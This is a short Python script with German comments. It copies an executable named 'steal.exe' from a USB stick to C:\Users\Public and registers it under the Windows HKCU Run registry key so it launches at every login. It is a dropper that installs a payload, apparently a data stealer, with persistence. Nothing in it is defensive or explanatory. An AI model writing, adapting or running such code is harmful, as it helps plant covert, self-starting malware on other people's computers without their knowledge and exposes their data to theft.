import winreg as reg
import os
import shutil

def copy_program():
    # Die Datei auf dem USB-Stick
    quelle = os.path.join(os.path.dirname(__file__), "steal.exe")

    # Ziel auf dem Computer
    ziel = r"C:\Users\Public\steal.exe"



    # Datei kopieren
    shutil.copy(quelle, ziel)

    return ziel


def add_to_autostart(programm_pfad):
    key = reg.HKEY_CURRENT_USER
    key_value = r"Software\Microsoft\Windows\CurrentVersion\Run"

    open_key = reg.OpenKey(
        key,
        key_value,
        0,
        reg.KEY_ALL_ACCESS
    )

    reg.SetValueEx(
        open_key,
        "steal",
        0,
        reg.REG_SZ,
        programm_pfad
    )

    reg.CloseKey(open_key)


if __name__ == "__main__":
    pfad = copy_program()
    add_to_autostart(pfad)

